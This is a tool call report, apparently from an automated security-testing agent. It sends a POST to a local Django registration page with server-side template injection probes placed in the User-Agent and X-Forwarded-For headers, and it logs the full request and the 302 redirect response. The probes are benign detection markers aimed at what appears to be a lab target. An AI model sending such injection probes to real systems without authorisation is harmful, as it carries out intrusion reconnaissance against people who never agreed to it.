# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: post_step1_header_injection_fi
- **Call ID**: 3IfGMPLifJoTC9EaOi7TLXpopTo

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
headers: |-
    Cookie: csrftoken=RI504twoLr1XDdJKMzyGE4yrkUKBZ4F6
    Referer: http://127.0.0.1:32795/accounts/register/step1/
    User-Agent: {% if 1==1 %}UA_SSTI{% endif %}
    X-Forwarded-For: {% if 1==1 %}XFF_SSTI{% endif %}
https: auto
method: POST
post-params: csrfmiddlewaretoken=KMOclNh4lDPW399uPiPDYLrTL5912Zz5rkJ2f6DiWUGJwcI4rHd9sFPaVPJsRT41&name=TestName&password=TestPass1234
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32795/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32795/accounts/register/step1/)
[info] request packet (462 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32795
User-Agent: {% if 1==1 %}UA_SSTI{% endif %}
Content-Type: application/x-www-form-urlencoded
Cookie: csrftoken=RI504twoLr1XDdJKMzyGE4yrkUKBZ4F6
Referer: http://127.0.0.1:32795/accounts/register/step1/
X-Forwarded-For: {% if 1==1 %}XFF_SSTI{% endif %}
Content-Length: 120

csrfmiddlewaretoken=KMOclNh4lDPW399uPiPDYLrTL5912Zz5rkJ2f6DiWUGJwcI4rHd9sFPaVPJsRT41&name=TestName&password=TestPass1234
[info] remote 127.0.0.1:32795 is open
[info] dns: 647ns, connect: 446.636µs, server: 17.670467ms, total: 18.564292ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:462] saved to /home/djx/yakit-projects/temp/http-request-305681599.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2661488889.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 03:49:20 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=akaahfsj8mye6m6u5sd1x88j6yjx7ffa; expires=Thu, 03 Dec 2026 03:49:20 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
